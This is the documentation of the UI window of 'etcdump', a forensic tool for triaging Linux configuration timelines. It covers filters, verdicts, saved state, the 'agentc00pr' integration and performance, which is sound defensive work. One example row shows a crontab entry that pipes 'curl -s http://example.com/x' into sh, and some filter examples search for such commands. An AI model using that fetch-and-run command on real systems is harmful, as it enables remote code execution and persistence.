# The window

[← README](../README.md)

`etcdump --ui` opens a window on timelines etcdump wrote before. It reads no evidence: write the timeline first, then open it.

```
etcdump -f disk.E01 -o out
etcdump --ui --ui-timeline out/timeline.csv
```

A configuration timeline has one row for each item of each configuration file of each Linux root: an account of `passwd`, a directive of a unit, a job of a crontab, an authorized key, under the time the file was last modified. A server gives some tens of thousands of rows, and nearly all of them are the distribution as it was installed. The questions put to it are of four kinds, and the window has a view for each: what each area of the configuration holds on each computer (**Areas**: cron, systemd, ssh, sudo...), which rules of the hunt fired and on how many items (**Rules**), what each account has to its name (**Users**: its keys, its sudo rules, its cron jobs, its shell start-up files), and which files the rows are of, or which folders (**Files**). Above them, a strip of the rows over time to see when the configuration was changed (an installation, an afternoon of changes by hand) and drag a time range on it; beside them, the **Timeline**: the table of the 19 columns with fast filters and the row picked in full (the file, the item, its value, the rule that judged it and why). Your verdict and note on a row are written into the CSV itself, in its `verdict` and `notes` columns, so the next tool that reads the timeline (agentc00pr, a spreadsheet, `grep`) sees them.

Everything the window does can be done from the command line with no window: see [The same from the command line](#the-same-from-the-command-line).

Contents: [Opening](#opening) · [The strip](#the-strip-rows-over-time) · [Timeline](#timeline) · [Filters](#filters) · [Detail, verdict and note](#detail-verdict-and-note) · [Areas, Rules, Users, Files](#areas-rules-users-files) · [Shortcuts](#shortcuts) · [agentc00pr](#agentc00pr) · [What is remembered](#what-is-remembered) · [Saved filters](#saved-filters) · [Options](#options) · [The same from the command line](#the-same-from-the-command-line) · [Pictures and hosts with no screen](#pictures-and-hosts-with-no-screen) · [How the window is drawn](#how-the-window-is-drawn) · [Large timelines](#large-timelines) · [When something fails](#when-something-fails)

## Opening

| How | What |
|---|---|
| `etcdump --ui` | The window with no timeline: it says how to open one. |
| `etcdump --ui --ui-timeline out/timeline.csv` | One timeline. |
| `etcdump --ui --ui-timeline web01/timeline.csv --ui-timeline srv01/timeline.csv` | Several: one table, in time order, each row knowing its file. |
| The **Open...** button | A file dialog; several files can be chosen. |
| A CSV dropped on the window | Opens in the place of what was open. |

A timeline is read on its own thread with a progress bar; the window stays free. Only a CSV with etcdump's 19 columns is opened: the timeline of another tool, a summary table given where a timeline goes, the JSON Lines output, a text dump of an area, a binary file, each is refused with its own code.

The status line at the bottom says what is open, how many rows are shown out of how many, the filters in force (hover it: the same rows as a command line), how many rows are picked and whether your marks are saved.

## The strip: rows over time

Above every view. Its caption (how long a bar spans, the tallest bar, what a drag does) is on a line of its own, and the bars are drawn under it: no bar, however tall, reaches the words. Each bar is the rows that pass the filters in a slice of time; its height goes by the square root of the count, so a quiet week is still seen beside the day the system was installed. The part of a bar in pink is rows a rule flagged, when the hunt filled the timeline.

- **Drag** over it: the time range becomes what was dragged over. The From and to boxes say it.
- **Double click**: the range is taken off.
- **usual span** (the default) draws where nearly all the rows lie: a timeline has a few times far from the rest (a file of the distribution dated 2019, a clock set wrong), and they would squeeze everything else into one bar. Those rows (one in 200 at each end, in timelines of 400 rows or more) are counted at the sides: `◀ 24 earlier`, `24 later ▶`.
- **whole span** draws from the first row to the last.
- **zoom to the range** makes the strip span the range chosen, to drag a narrower one inside it.
- The white line is the row in the detail. Rows with no time (a deleted file whose entry kept no time) are counted under the strip and never drawn.

## Timeline

Every row, in time order, oldest first; the rows with no time come before the rest. A click on the `timestamp` header turns the order.

- The columns are the columns of the CSV, in its order and under its names. The table opens with `timestamp, computer, state, user, area, path, key, item_type, detail, hunt, verdict, notes`; **Columns** chooses among the 19. A column with nothing in any row of this timeline (the hunt's, when `--no-hunt` wrote it; `notes`, before any is written) is left out until asked for.
- **The columns fit the table.** When the window is too narrow for all of them (1280 points wide with the detail open leaves the table about 885), the columns first get narrower, down to the width where each can still be read, and then the ones that say least leave the table: of the usual ones `computer` first, then `notes`, `item_type`, `state`, `user`, `verdict`, `hunt`, `area`. `timestamp` and `path` never leave; `timestamp` keeps the day and the time to the second whole (166 points) and `path` at least 172 points. The button says how many gave way (`Columns −4`) and its menu names them; they come back when there is room (a wider window, the detail closed). Nothing is lost: the detail shows every field of the row. **Fit them to the window** in that menu, unticked, keeps every column at its width and lets the table move sideways instead.
- Drag the right edge of a column name to size it; a column sized by hand keeps that width and does not give way. Double click the edge for its usual width. Right click a column name: move it left or right, its usual width, take it out. **The usual** in the Columns menu puts back the usual columns, order and widths.
- `path` shows the folders faintly and the name of the file plainly; when the path is longer than the cell, the middle is cut and the name of the file stays.
- `key` is what names the item inside its file: the account of a line of `passwd`, the directive of a unit (`Service.ExecStart`), the schedule of a cron job (`*/5 * * * *`), the comment of an authorized key.
- `detail` shows the value of the item plainly and, faintly after it, what etcdump adds to every row: the line of the file and the times of the file (`line=3 | file_modified=... | file_changed=... | file_created=...`).
- `item_type` is coloured by kind: what runs something (`cron_job`, `at_job`, `command`) warm, who may log in or act as whom (`account`, `sudo_rule`, `authorized_key`, `pam`) blue, what brings other configuration in (`include`, `apt_source`) light, plain settings plain.
- `state` says how the row was obtained: `live` (the file as it is), `vss` (read from a snapshot) and `deleted` (a deleted file or a previous version recovered) in their colours.
- A row a rule flagged has a bar at its left and a tint: pink for `significant`, yellow for `candidate`.
- The day is said once: a row of the same day as the row above shows it faintly.
- Only the rows in sight are drawn. The wheel, the bar at the right, PgUp/PgDn, Home and End move.

Click a row to pick it. Shift + click picks up to it, Ctrl (or Cmd) + click adds or removes one. Right click: copy the path, the value or the row as the CSV has it; every row of this file; every row of the rule that fired on it; everything under its folder; leave its folder out; only this key, this area or this user; a minute, an hour or the day around it; open agentc00pr on it; mark it.

When no row passes the filters, the table says which filters leave none.

## Filters

All of them are asked together (AND).

**The filter box** (key `/`). The text is the same `--ui-filter` takes.

| Typed | Keeps the rows |
|---|---|
| `nopasswd` | whose path, key or value contains `nopasswd`, any case |
| `"curl -s"` | the same, the words with their space |
| `path:cron` | whose `path` contains it |
| `path^etc/cron.d` | of every file under that folder (`^` is only for `path`; a path tells capital letters apart) |
| `path=etc/ssh/sshd_config` | of that file alone |
| `key=PermitRootLogin`, `name:exec` | by key |
| `type=cron_job\|sudo_rule` | with either item type |
| `value:/tmp/`, `-value:run-parts` | whose value (the `detail` column) contains it, or does not |
| `area=cron\|systemd`, `area=keys user=alice` | of an area, of a user |
| `computer:srv`, `host=web01` | by computer |
| `user!=root`, `-user=root` | whose `user` is not |
| `artifact=etc:cron:deleted`, `kind:vss` | by artifact: the area and how the row was obtained |
| `rule=LNX-RUNS-FROM-TEMP`, `rule:crontab` | a rule of that name fired on them, or one whose name contains the text |
| `severity=high`, `severity=high\|medium` | a rule of that severity fired on them |
| `technique=T1053.003`, `technique:T1053` | a rule with that ATT&CK technique fired on them |
| `size>1k`, `size<=512` | by the size of the file in bytes (`k`, `m`, `g`, `t`) |
| `state=live`, `state=vss`, `state=deleted` | by how the row was obtained |
| `hunt=flagged`, `hunt=significant`, `hunt=candidate`, `hunt=habitual`, `hunt=none` | by what the hunt said |
| `hunt_score>=50` | by score, 0 to 100 |
| `verdict=marked`, `verdict=unmarked`, `verdict=confirmed`, `verdict=suspicious`, `verdict=benign` | by your verdict |
| `note:persistence` | whose note contains `persistence` |
| `source:web01.tar.gz`, `time_source=changed`, `event_id=0` | any of the 19 columns, by name |

Columns are the 19 of the CSV, `timestamp` excepted (the time range is its filter); `host` is `computer`, `kind` is `artifact`, `id` is `event_id`, `file` is `path`, `item` and `name` are `key`, `type` is `item_type`, `value` and `data` are `detail`, `source` and `evidence` are `source_file`, `score` is `hunt_score`, `why` is `hunt_why`, `note` is `notes`. `rule`, `severity` and `technique` are no columns: they are read out of `hunt_why`, where each rule that fired is written as `rule NAME (severity): why [technique]`; a row with two rules passes when either one is asked for. `=none` asks for an empty cell. A text with `:` or `=` in it goes after its column (`artifact=etc:cron`) or in quotes (`"uid=0"`). A filter that cannot be read says why in red, with its code, and the rows stay as they were.

**The fast filters**, beside the box: **Computer**, **Area**, **User**, **State**, **Type** (the values the timeline has, with their counts), **Hunt** (flagged, significant, candidate; shown when the hunt filled the timeline), **Verdict** (marked, not marked, each verdict).

**The time range**: the From and to boxes (a day, or a day and an hour, UTC; the end is included, and a day alone ends at its last second), or a drag over the strip. Rows with no time are outside any range.

**Clear every filter** takes them all off.

## Detail, verdict and note

The row picked is shown in full at the right: the name of the file as its title with its folder under it, the area (with the user and the state when they say something), then **the item**: its key, its type, its line in the file and the size of the file, and its value in a frame, wrapped over as many lines as it takes (the first 6,000 characters of a longer one; the CSV has it whole). A click on the value, or on any field, copies it. Then **the rules**: what the hunt said of the row (`significant`, `candidate`, `habitual`) with its score, and each rule that fired with its severity, its technique and why it fired; a click on a rule shows every row it fired on (`rule=NAME`). Then **when**: the time of the row to the last digit the timeline has, which time of the file it is (`time_source`: `modified`, `changed`, `created`, the last password change of `shadow`, the install time of a package) and the other times of the file. Then **where**: how the row was obtained (and what `vss` or `deleted` means), the computer, the whole path, and the evidence the file was read from. Three buttons narrow from it: **Every row of this file**, **Its folder and what is under it**, **This key everywhere**.

Drag the left edge of the detail to make it wider or narrower; the table always keeps the room it needs for `timestamp` and `path`, and a double click on the edge gives the detail its usual width.

The detail stays on its row. It is closed by its Close button (the ×), by Esc, or by picking another row; a second click on the same row, a change of filter, of time range or of view, a write that ends, do not close it nor move it. A filter that leaves the row out does not move the detail to another row: it says "not among the rows shown" and waits until another row is picked. A key pressed then marks nothing, so a verdict never lands on a row that is not on the screen.

**Verdict**: the three buttons, or the keys `1` confirmed, `2` suspicious, `3` benign. The same again takes it off; `0` takes off whatever it has.

**Note**: one line, 4000 characters at most; the `N` key types in it. It is written when the box is left, when another row is picked, when another timeline is opened or this one read again, and when the window closes. What is being typed is never dropped by a change of filter, of time range or of view.

**Several rows picked**: the verdict goes on every one of them, and a note typed in the box for all of them is written on each with its button. When all of them already have the verdict, the key takes it off; when only some do, it gives it to the rest.

Marks are written into the timeline through a temporary file beside it that then takes its place: the timeline is never half written. Every other byte of every row stays as it was. Before a mark is written the row is checked to be the row that was read; if another program rewrote the file, nothing is written and the window says so (`ED783`), with a button to read the file again.

## Areas, Rules, Users, Files

Four summaries of the rows shown: the filters and the time range narrow what is summed, so an afternoon dragged on the strip gives which areas, which accounts and which files were changed that afternoon. Each line has its share of the rows as a bar (the part recovered from deleted files in its colour), its rows, how many different files, the rows from deleted files, the rows flagged, and the first and the last time of its rows (to the second).

| View | A line is | Its own columns | It answers |
|---|---|---|---|
| **Areas** (`A`) | an area of the configuration on a computer (`cron` of `web01`), with what the area reads | the accounts its rows name, the rows a high rule flagged | What does this machine have in cron, in sudo, in ssh? Which area has the findings, the deleted files? |
| **Rules** (`R`) | a rule that fired, on every computer together, with its severity, its technique and what it means | the computers it fired on, the rows the clean reference also has (`habitual`) | What did the hunt find? Which finding is on one machine alone, which on all of them? |
| **Users** (`U`) | an account on a computer: the rows whose `user` it is | its rows of the areas `keys`, `sudo`, `cron` (with `at`) and `shell` | What can this account do and start: which keys log in as it, what may it run as root, what runs in its name? |
| **Files** (`P`, of path) | a file of a computer, or a **folder** 1 to 4 components from the root with everything under it (`etc/systemd`, `home/alice`) | the area (none for a folder that holds several), the rows a high rule flagged | Which files were changed, and when? Which folder has the deleted rows, the flagged ones? |

- **most** orders the lines: by rows, by different files, by rows deleted, by rows flagged, by last changed or by first changed.
- **Enter**, Space or a double click goes to the Timeline with the line written into the filter and its first row picked: `area=cron` from Areas, `rule=LNX-RUNS-FROM-TEMP` from Rules, `user=alice` from Users, `path=etc/crontab` for a file and `path^etc/cron.d` for a folder from Files; each with `computer=…` when the timeline has several, but for a rule, whose line is of every computer. The filter finds exactly the rows the line counted.
- A row with two rules is counted in the line of each: the lines of Rules add up to more than the rows flagged.
- 20,000 lines are listed at most; `--areas-out`, `--rules-out`, `--users-out` and `--files-out` write them all.

## Shortcuts

No key is taken while a text is being typed (the filter, a note, a dialog), nor with Ctrl, Cmd or Alt held: Ctrl+1 is not a verdict.

| Key | What |
|---|---|
| `↓` `J` | The row below (in a summary: the line below) |
| `↑` `K` | The row above |
| Shift + `↓` `↑` | Pick the rows from the one picked to the one moved to |
| `PgDn` `PgUp` | A screen of rows down, up |
| `Home` `End` | The first row shown, the last |
| `Enter` `Space` | Open or close the detail of the row (in a summary: show the rows of the line) |
| `1` | Verdict: confirmed (again takes it off) |
| `2` | Verdict: suspicious |
| `3` | Verdict: benign |
| `0` | Take the verdict off |
| `N` | Type the note of the row picked (Esc leaves the note, and it is written) |
| `F` | The next row a rule flagged; Shift + `F` the one before |
| `/` | Type in the filter |
| `T` `A` `R` `U` `P` | The views: Timeline, Areas, Rules, Users, Files (`P`, of path) |
| `?` | This list |
| `Esc` | Close a dialog; leave a text; let go of the rows picked; close the detail |
| Click | Pick a row. Shift + click: up to it. Ctrl or Cmd + click: it too |
| Right click | What can be done with the row: copy, narrow, mark, agentc00pr |

Esc closes a dialog before it does anything else: with a dialog open, the first Esc closes it and the rows picked stay picked.

## agentc00pr

agentc00pr is the case workbench of the family: the same evidence through every tool, one timeline of them all.

**From here to agentc00pr.** The **agentc00pr** button takes the timeline into a case and opens agentc00pr on it; with rows picked, agentc00pr opens on those rows alone (2000 at most). When this window was opened from agentc00pr (the variable `AGENTC00PR_CASE` names the case), the case is the one it came from; otherwise a dialog lists the cases agentc00pr has, or makes a new one. agentc00pr is found through the variable `AGENTC00PR_EXE`, beside etcdump, or on the `PATH`. With no window: `--to-agentc00pr`. What etcdump runs:

```
agentc00pr --cases                                                  the cases it has, for the dialog
agentc00pr --case FOLDER [--new-case NAME] --add out/timeline.csv --scan
agentc00pr --case FOLDER --panel investigate --load-all [--events-file FILE]
```

**From agentc00pr to here.** agentc00pr opens this window on the rows picked there with `--ui --ui-timeline <CSV> --ui-events-file <FILE>` (or `--ui-event` for a few). Each line names one row with six fields between commas:

```
TIME,PATH,KEY,COMPUTER,ARTIFACT,DETAIL
2026-11-03 09:14:31.250000,var/spool/cron/crontabs/alice,*/5 * * * *,web01,etc:cron,user=alice command=curl -s http://example.com/x | sh | line=1 | file_modified=2026-11-03T09:14:31.250000Z
```

| Field | Column of the CSV | How it is compared |
|---|---|---|
| `TIME` | `timestamp` | To the digits given: `2026-11-03 09:14:31` names every row of that second. Space or `T`, with or without `Z` |
| `PATH` | `path` | Exactly |
| `KEY` | `key` | Exactly |
| `COMPUTER` | `computer` | By its short name, letters in any case (`web01.example.com` and `WEB01` are the same); a row with no computer cannot contradict it |
| `ARTIFACT` | `artifact` | Exactly |
| `DETAIL` | `detail` | Exactly; it is everything after the fifth comma, commas and all |

The items of one file share its time, so the key and the detail are what tell them apart, and the detail ends with the line of the file (`line=3`): two items of one file with the same key (two `auth` lines of a PAM file) are still two names. The same item of the same file read as it is and from a snapshot carries another artifact (`etc:cron` and `etc:cron:vss`), so those are two names too; two rows that agree in all six are both shown. A path or a key with a comma in it cannot be written between commas: agentc00pr leaves that field empty, and the row is named by the other five. In agentc00pr's timeline of every tool the six are its columns Time, SrcComputer (the path), SrcIp (the key), Host, Artifact and Detail.

An empty field asks nothing. The rows named are the only ones shown, with a chip above the table to see all the rest. If none of them is in the timeline opened, the window says so (`ED810`) instead of showing an empty table.

## What is remembered

The window opens a timeline as it was left: the view, the text of the filter box and the fast filters, the time range and the span of the strip, the order, the columns (which, in what order, how wide), whether the detail is open and how wide, what the Files view sums at and the order of a summary, the row picked, the saved filters, and the case of agentc00pr the timeline was taken to. Each is written a moment after it changes, on a thread of its own: the window never waits for the disk.

**Where.** One file, and which one depends on where the timeline is:

| The timeline is | What etcdump keeps of it is in |
|---|---|
| in no case of agentc00pr (no folder above it holds a `case.json`) | `BASE.etcdump` next to it: `out/timeline.csv` → `out/timeline.etcdump` |
| inside a case (a folder above it holds `case.json`; the nearest one counts) | the `case.agentc00pr` of that case, under `timelines` → the path of the timeline from the case → `etcdump`. Nothing is written next to the timeline. |

`etcdump --state out/timeline.csv` says which of the two, why, and what is in it:

```
$ etcdump --state out/timeline.csv
Kept in: out/timeline.etcdump (the timeline is in no agentc00pr case: no folder above it holds a case.json; etcdump's own file, next to the timeline)
  filters        2 saved filter(s): cron jobs, the night
  timeline       the timeline it is of: timeline.csv
Size: 190 bytes in timeline.etcdump
```

- **The file is made only when there is something to remember.** A timeline opened and closed with nothing changed leaves no file. A window brought back to how a new one opens (no filter, the usual columns) takes its part out of the file. Reading evidence (`-d`, `-f`, `-o`) writes the text dumps and the timeline, and nothing about the window; what was remembered of a timeline stays when the timeline is written again.
- **It is small whatever the timeline.** Rows are not kept in it, only how the window was left: a session with a filter, fast filters, a range, columns moved and sized and a row picked is under a kilobyte, on a timeline of 20 rows or of 2,000,000. The four summaries (Areas, Rules, Users, Files) are not kept: they are worked out from the rows each time, on other threads.
- **What the command line gives wins.** `--ui-filter`, `--ui-from`, `--ui-to`, `--ui-view`, `--ui-columns`, `--ui-newest-first`, `--ui-row`, `--files-depth` and rows named by agentc00pr (`--ui-event`) each take the place of the remembered one; the rest is put back. `--ui-fresh` puts nothing back.
- **The file is JSON**, written whole through a temporary file that takes its place, with a lock on it while it is read and written, so two programs (two windows, a window and a command line, etcdump and agentc00pr) do not lose each other's changes. Keys etcdump does not know, at any depth, are written back as they were found. Inside `case.agentc00pr` etcdump reads and writes only its own object of its own timeline; `case.json` is never written.
- **A file that does not read is never written over** (`ED860_STATE_CORRUPT`): the window says so, works, and remembers nothing until the file is repaired or removed. A folder that cannot be written is `ED861_STATE_WRITE`; a file held by another program for more than 5 seconds is `ED863_STATE_BUSY`; a network share that gives no file locks is said once (`ED866_STATE_NO_LOCK`) and written without one.
- **Two timelines that would share a name**: `timeline.csv` and `timeline.etcdump.csv` both ask for `timeline.etcdump`. The file names its timeline in a `"timeline"` key; the second one takes `timeline.etcdump.etcdump`, for as long as `timeline.etcdump` is the file of `timeline.csv` (alone in its folder, `timeline.etcdump.csv` has `timeline.etcdump`). When there is no other name to take (`timeline.csv` and `timeline.tsv`), the second timeline is refused with `ED865_STATE_OTHER` and the file of the first is left as it is.
- **No other file is looked at.** The one place above is the only one read and the only one written; there is no second place, and no option that takes a file in from anywhere else.
- **A part that does not read is set aside alone** (`ED871_STATE_UNREAD`). The file is read part by part: `window.span`, `window.widths.size`, `window.quick.hunt`, `filters[2]`, `agentc00pr.case`. A part that is there and is not of the kind this etcdump reads (`"span": "decade"`, `"newest_first": "yes"`, a view, a column or an order of a summary a later etcdump added, a saved filter whose `filter` is not text) is not used: the window takes the usual value for it, says once which parts (`--state` names them too), and every later writing puts each of them back exactly as it was found. Everything else is read and written as always, so a file a later etcdump wrote loses nothing by being opened with this one. A setting whose part does not read is not remembered until the part is repaired or taken out of the file; a saved filter that does not read is not listed and cannot be saved over, renamed or deleted (`ED871_STATE_UNREAD`, exit code 1).
- **Pictures write nothing.** `--ui-shot` reads what is remembered and never changes it.

| To get | Command |
|---|---|
| Where it is kept, why, what it holds | `etcdump --state out/timeline.csv` |
| One part as JSON (`window`, `filters`, `agentc00pr`, any other key, or `all`) | `etcdump --state out/timeline.csv --state-part window` |
| The same into a file | `etcdump --state out/timeline.csv --state-part all --state-out kept.json` |

`--state-out` writes to a file and not to standard output; it does not write over a file that exists (`ED867_STATE_OPTIONS`). A part that is not kept is `ED864_STATE_PART`, and the message names the parts there are. `--state` reads only that file: the timeline is not loaded, so it answers at once on a timeline of any size. `--state` goes alone with its own options: with `--ui`, a table option or evidence to read it is refused (`ED867_STATE_OPTIONS`).

## Saved filters

A filter you come back to (the text of the filter box, the fast filters and the time range together) is saved under a name for its timeline, in the same file. **Saved** in the filter bar: *Save the filter as...* asks for a name; each saved filter is listed there with what it asks, and a click applies it in the place of the filters in force; *rename* and *delete* are beside each one.

- A name is one line of up to 80 characters; capital letters do not tell two names apart (`Night` and `night` are the same filter). Saving under a name that exists writes over it. A name that is empty, too long, or the name of another filter when renaming is `ED868_STATE_FILTER_NAME`.
- The fast filters are saved as text: `area=cron`, `state=deleted`, `computer=web01`. Applied, they are in the filter box, where they can be edited.
- A saved filter with nothing in it is refused (`ED870_STATE_FILTER_EMPTY`): every row passing is not a filter.
- Up to 200 for a timeline.

| In the window | On the command line |
|---|---|
| Saved > Save the filter as... | `etcdump --state out/timeline.csv --save-filter "cron jobs" --ui-filter "area=cron|at" --ui-from "2026-11-03 14:00"` |
| The Saved menu | `etcdump --state out/timeline.csv --list-filters` (one a line: name, filter, from, to, separated by tabs) |
| A click on a saved filter | `--use-filter "cron jobs"` with `--ui` or with any table: `etcdump --ui-timeline out/timeline.csv --use-filter "cron jobs" --filter-out rows.csv` |
| rename | `etcdump --state out/timeline.csv --rename-filter "cron jobs=scheduled"` |
| delete | `etcdump --state out/timeline.csv --delete-filter "scheduled"` |

With `--use-filter`, more `--ui-filter` text narrows further, and a `--ui-from` or `--ui-to` given takes the place of the saved one. A name that is not saved is `ED869_STATE_FILTER_NOT_FOUND`, and the message lists the names there are.

## Options

Window options need `--ui`. The ones marked *both* also narrow the tables written with no window.

| Option | What |
|---|---|
| `--ui` | Open the window. Cannot go with `-d`, `-f`, `-o` or any option that reads evidence. |
| `--ui-timeline <CSV>` | A timeline to open; repeat for several. *both* |
| `--ui-view <VIEW>` | `timeline` (default), `areas`, `rules`, `users` or `files`. |
| `--ui-from <TIME>`, `--ui-to <TIME>` | The time range, UTC: `YYYY-MM-DD`, `YYYY-MM-DD HH:MM[:SS]` or with a `T` and a `Z`. The end is included. *both* |
| `--ui-filter <FILTER>` | The text of the filter box; repeatable. *both* |
| `--ui-event <ROW>` | Only this row, as `TIME,PATH,KEY,COMPUTER,ARTIFACT,DETAIL`; repeatable. *both* |
| `--ui-events-file <FILE>` | Rows as `--ui-event` takes them, one a line; empty lines and lines starting with `#` are skipped. *both* |
| `--ui-row <N>` | Open with the Nth row shown picked (from 1). |
| `--ui-columns <LIST>` | `default`, `all`, or names between commas. |
| `--ui-newest-first` | The newest row at the top. |
| `--ui-agentc00pr` | Open on the dialog that takes the timeline to agentc00pr. |
| `--ui-shortcuts` | Open on the list of what each key of the keyboard does. |
| `--ui-renderer <NAME>` | `glow` (OpenGL), `software` (the CPU) or `picture` (no window). Chosen by itself when not given. The environment variable `ETCDUMP_UI_RENDERER` says the same when the option is not given. |
| `--ui-motion` | Keep the effects (the fade of a tip, the slide of a menu) when the CPU draws the window. See [How the window is drawn](#how-the-window-is-drawn). |
| `--ui-fresh` | Open as if the timeline had never been opened: nothing remembered is put back. What is remembered stays in its file until something is changed in the window. |
| `--use-filter <NAME>` | Narrow the rows with a filter saved under this name for the first timeline. *both* |
| `--ui-shot <PNG>` | Write a picture of the window once everything has opened, and close. |
| `--ui-shot-after <SECONDS>` | Wait before the picture (0.4). |
| `--ui-shot-scale <N>` | Pixels for each point, 1 to 3. |
| `--ui-shot-size <WxH>` | The size of the window in the picture, 800x500 to 7680x4320 (1500x940). |
| `--ui-max-rows <N>` | Refuse a table of more rows than this. *both* |
| `--files-depth <DEPTH>` | What the Files view sums at: `file` (each file by itself, the default), or 1 to 32 components from the root, each line a folder with everything under it (2 gives `etc/systemd`, `etc/ssh`, `home/alice`). *both* |

## The same from the command line

Each of these works on `--ui-timeline` with the same `--ui-from`, `--ui-to`, `--ui-filter` and `--ui-event`, and opens no window. `-` as the file writes to standard output; what was done is said on standard error (`-q` silences it).

| In the window | On the command line |
|---|---|
| The rows the filters leave | `--filter-out <CSV>`: those rows, byte for byte, under the 19-column header |
| The strip | `--density-out <CSV>` (`--density-bucket 10m`): `bucket_start_utc, bucket_seconds, rows, live, vss, deleted, flagged` |
| Areas | `--areas-out <CSV>`: `computer, area, rows, files, users, deleted, flagged, significant, first_utc, last_utc` |
| Rules | `--rules-out <CSV>`: `rule, severity, technique, rows, files, computers, flagged, habitual, deleted, first_utc, last_utc, why` |
| Users | `--users-out <CSV>`: `computer, user, rows, files, keys, sudo, cron, shell, deleted, flagged, first_utc, last_utc` |
| Files | `--files-out <CSV>` (`--files-depth 2` for folders): `computer, area, path, rows, files, deleted, flagged, significant, first_utc, last_utc` |
| A verdict on the rows picked | `--mark confirmed\|suspicious\|benign\|none` on the rows the filters leave |
| A note | `--note "text"` (an empty text takes it off) |
| A saved filter | `--use-filter <NAME>`; `--state <CSV>` with `--save-filter`, `--list-filters`, `--rename-filter`, `--delete-filter` ([Saved filters](#saved-filters)) |
| What is remembered of the timeline | `--state <CSV>`, `--state-part <NAME>`, `--state-out <FILE>` ([What is remembered](#what-is-remembered)) |
| The agentc00pr button | `--to-agentc00pr <FOLDER>` (`--agentc00pr-name <NAME>` for a new case) |

```
# what was changed in cron and systemd that afternoon, as a CSV
etcdump --ui-timeline out/timeline.csv --ui-from "2026-11-03 14:00" --ui-to "2026-11-03 18:00" --ui-filter "area=cron|systemd" --filter-out changed.csv

# the items of deleted files that run something from /tmp, marked suspicious with a note
etcdump --ui-timeline out/timeline.csv --ui-filter "state=deleted value:/tmp/" --mark suspicious --note "to review"

# every row a high rule fired on, and which rules they were
etcdump --ui-timeline out/timeline.csv --ui-filter "severity=high" --filter-out high.csv --rules-out -

# which folders were changed in that hour, two components deep
etcdump --ui-timeline out/timeline.csv --ui-from "2026-11-03 14:00" --ui-to "2026-11-03 14:59" --files-out - --files-depth 2

# what each area holds and what each account has
etcdump --ui-timeline out/timeline.csv --areas-out areas.csv --users-out users.csv

# into a case of agentc00pr
etcdump --ui-timeline out/timeline.csv --to-agentc00pr cases/intrusion --agentc00pr-name intrusion
```

`--mark` and `--note` refuse to write on every row when no filter is given (`--mark-all` allows it) and on more than 100,000 rows at once (`--mark-limit`). An output that is one of the timelines being read is refused.

Exit codes of these runs, as of every run of etcdump: 0 done; 2 a mistake in what was asked (an option, a filter, a saved filter that is not there); 3 an output that could not be written (a table, the marks, a picture, the file of what is remembered); 1 anything else that could not be done (a timeline that cannot be read, agentc00pr refusing).

A run that reads evidence needs `-o`; without it, it ends with `ED003_CLI_NO_OUTPUT`. The options of this page need none.

## Pictures and hosts with no screen

`--ui-renderer picture --ui-shot window.png` draws the window in memory with the CPU and writes the picture: no window is opened and no display is needed. It is how the tests of the window are made.

```
etcdump --ui --ui-timeline out/timeline.csv --ui-view rules --ui-renderer picture --ui-shot rules.png --ui-shot-size 1920x1080 --ui-shot-scale 2
```

A picture reads what is remembered of the timeline and writes nothing; `--ui-fresh` draws it as a timeline never opened.

## How the window is drawn

**OpenGL, or the CPU.** With a screen, the window is drawn with OpenGL. Where there is no graphics card to speak of (a VM without a GPU, a remote desktop session), etcdump draws with the CPU from the start. Where OpenGL was tried and could not open the window, etcdump says so in one line (`ED832_WINDOW_FELL_BACK`), starts the same command again with `ETCDUMP_UI_RENDERER=software` in its environment, waits for it, and ends with its exit code; the command started again does not try a third time. When it cannot be started again, that is `ED834_WINDOW_START_AGAIN`. The status line says which of the two draws. `--ui-renderer software` asks for the CPU, `--ui-renderer glow` for OpenGL and nothing else.

**A window left alone draws nothing.** A frame is drawn when something changes: a key, the mouse, rows arriving. With a timeline open and nothing under way, the window asks for no frame at all and uses no processor. While something is under way (a timeline being read, a filter narrowing the rows, a summary being counted, marks being written) it draws ten times a second to show the progress; behind another window, twice a second. A window that does not have the focus does not look at the files either: whether another program wrote the timeline is checked when the window is used, not on a timer.

**Effects.** With OpenGL the small effects (a tip fading in, a menu sliding open, a scroll that eases) are on. Drawn by the CPU they are off: each step of an effect is a whole frame worked out by the processor, and a click should be answered by one frame, not by ten. `--ui-motion` keeps them on. Whatever draws, when 24 frames in a row each take more than 80 ms the effects are turned off, once, and a line across the window says so (`ED833_WINDOW_SLOW_FRAMES`, a warning); with `--ui-motion` they stay on.

**The cost of a frame does not depend on the size of the timeline**: only the rows in sight are drawn (about 40), and no frame goes over the others.

**Threads.** Reading, filtering and the summaries use the processors of the machine less one, which is left to the window so it answers while a timeline of millions of rows is read. `--threads N` asks for a number.

## Large timelines

- A timeline is read once into memory: about 340 bytes of memory a row (a row of a configuration timeline is about 370 bytes of CSV: the value, the line and the three times of its file).
- Reading, filtering, the strip and the four summaries run on other threads. A frame draws the rows in sight and goes over no others.
- A filter typed is asked for when the typing stops. A change of time range is instant: the rows are in time order, so a range is two searches.
- One table holds 4,294,967,294 rows at most; `--ui-max-rows` sets a lower limit.
- **The memory is checked before a large timeline is read.** When the files add up to 64 MB or more, etcdump asks the system how much memory is free and refuses to start when the timelines would need more (1.0 bytes of memory for each byte of CSV, measured): `ED747_TABLE_MEMORY`, with the three figures (`the timelines are 9.3 GB and would take about 9.3 GB of memory; 6.1 GB are free`). Nothing is read, so the machine does not start to swap. Narrow the timeline first (`--filter-out` with a time range writes a smaller one) or close what holds the memory. `ETCDUMP_UI_MEMORY_CHECK=off` in the environment reads whatever the memory; a size (`ETCDUMP_UI_MEMORY_CHECK=8g`) is taken as the free memory in the place of what the system says.
- Measured on a configuration timeline of 2,000,000 rows (749 MB of CSV, 40,246 different files in 15 areas of 40 computers), release build, drawn by the CPU on an 18-processor machine, from the command to the first picture written, with the highest memory the process reached:

| What | Time | Memory at the highest |
|---|---|---|
| The Timeline, every row | 1.7 s | 453 MB |
| The Timeline with a filter given (`path^etc/systemd`: 18,818 rows left) | 1.6 s | 670 MB |
| The Timeline with a word looked for in the path, the key and the value of every row | 1.6 s | 673 MB |
| Areas (639 lines) | 1.7 s | 677 MB |
| Rules (8 lines) | 1.6 s | 674 MB |
| Users (358 lines) | 1.6 s | 677 MB |
| Files, each file by itself (40,246 lines) | 1.7 s | 684 MB |
| Files at a depth of 2 (1,159 lines) | 1.7 s | 677 MB |
| `--filter-out` with that filter, no window (18,818 rows written) | 1.9 s | 623 MB |
| `--files-out`, each file (40,246 lines written) | 1.6 s | 638 MB |
| `--files-out --files-depth 2 --areas-out --rules-out --users-out` together | 1.7 s | 631 MB |

## When something fails

